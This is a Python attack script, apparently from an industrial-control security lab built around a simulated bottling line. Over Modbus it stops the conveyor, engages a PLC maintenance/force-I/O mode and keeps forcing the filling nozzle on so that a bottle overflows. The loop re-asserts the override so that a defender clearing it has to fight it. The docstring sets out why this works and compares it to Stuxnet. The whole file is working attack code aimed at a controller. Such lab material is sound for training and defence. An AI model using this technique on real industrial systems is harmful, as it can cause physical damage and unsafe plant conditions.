#!/usr/bin/env python
"""New attack, no original counterpart — the maintenance-mode-style force
I/O attack the original overflow request (Maxime Puys, 2026-09-25 progress
meeting: NOZZLE held on with the rest of the line off, overflowing a
bottle at the station) actually needed, and which force_coil_lie.py's
docstring documents as NOT reproducible with a plain forced Coil write
alone.

A plain forced write to NOZZLE (what force_coil_lie.py does) has zero
physical effect: the Soft-PLC's scan cycle re-asserts its own computed
value every ~100ms (ARCHITECTURE.md §6.1), so a bottle fills to
completion on schedule no matter how fast you flood the Coil. This script
instead engages NOZZLE_MAINTENANCE first (ARCHITECTURE.md §6.4) — a
second, real PLC feature (a maintenance/force-I/O mode, the kind Stuxnet
abused) that suspends that re-assert for NOZZLE specifically — and only
then forces NOZZLE itself. With the re-assert suspended, the forced value
genuinely sticks, and worldSim.js's fill step (deliberately uncapped,
§6.4) lets fillLevel climb past BOTTLE_CAPACITY for real.

Also writes RUN=0 once, up front: with the conveyor stopped, a bottle
already at the station stays there indefinitely instead of the Soft-PLC
moving it on once LEVEL trips (MOTOR isn't in maintenance mode here, so
it still obeys the state machine — RUN=0 is what keeps it at false, not a
second maintenance override). This reproduces the original request
("NOZZLE stays on, everything else off") using only one maintenance
override, not two.

fillLevel itself isn't exposed over Modbus (only RUN/MOTOR/NOZZLE/
*_MAINTENANCE/LEVEL/CONTACT are — see common.py) — --verify uses the only
protocol-visible proxy available: LEVEL normally clears once a full
bottle is discharged and a new empty one arrives, so a LEVEL that trips
true and then simply never clears again, for as long as this script keeps
NOZZLE forced, is the Modbus-visible signature of a bottle silently
overflowing. Watch the frontend's World View (the bottle turns red and
"drips" once fillLevel exceeds capacity, ARCHITECTURE.md §6.4) to see the
actual overflow.
"""

import argparse
import time

from common import (
    LEVEL,
    NOZZLE,
    NOZZLE_MAINTENANCE,
    RUN,
    UNIT_ID,
    connect,
    run_until_interrupted,
)


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=502)
    parser.add_argument(
        "--verify",
        action="store_true",
        help="poll LEVEL and report, once per second, how long it's been stuck true without clearing",
    )
    args = parser.parse_args()

    client = connect(args.host, args.port)

    print(f"Stopping the line (RUN=0) on {args.host}:{args.port}...")
    client.write_coil(RUN, False, slave=UNIT_ID)

    print("Engaging NOZZLE_MAINTENANCE, then forcing NOZZLE=1 (Ctrl+C to stop)...")

    stuck_since = None
    last_level = False
    last_report = time.monotonic()

    def step():
        nonlocal stuck_since, last_level, last_report

        # Re-assert every iteration, not just once: a defender clearing
        # NOZZLE_MAINTENANCE (or NOZZLE itself) by hand should have to
        # fight this loop the same way deny_stop.py's flood does, rather
        # than the attack silently ending after one write pair.
        client.write_coil(NOZZLE_MAINTENANCE, True, slave=UNIT_ID)
        client.write_coil(NOZZLE, True, slave=UNIT_ID)

        if not args.verify:
            return

        rr = client.read_discrete_inputs(LEVEL, count=1, slave=UNIT_ID)
        if rr.isError():
            return
        level = rr.bits[0]
        now = time.monotonic()
        if level and not last_level:
            stuck_since = now
        if not level:
            stuck_since = None
        last_level = level

        if stuck_since is not None and now - last_report >= 1.0:
            print(
                f"  LEVEL has been stuck true for {now - stuck_since:.1f}s straight — "
                "normally it clears once the bottle is discharged; a bottle sitting "
                "at the station is silently overflowing instead"
            )
            last_report = now

    run_until_interrupted(client, step)


if __name__ == "__main__":
    main()
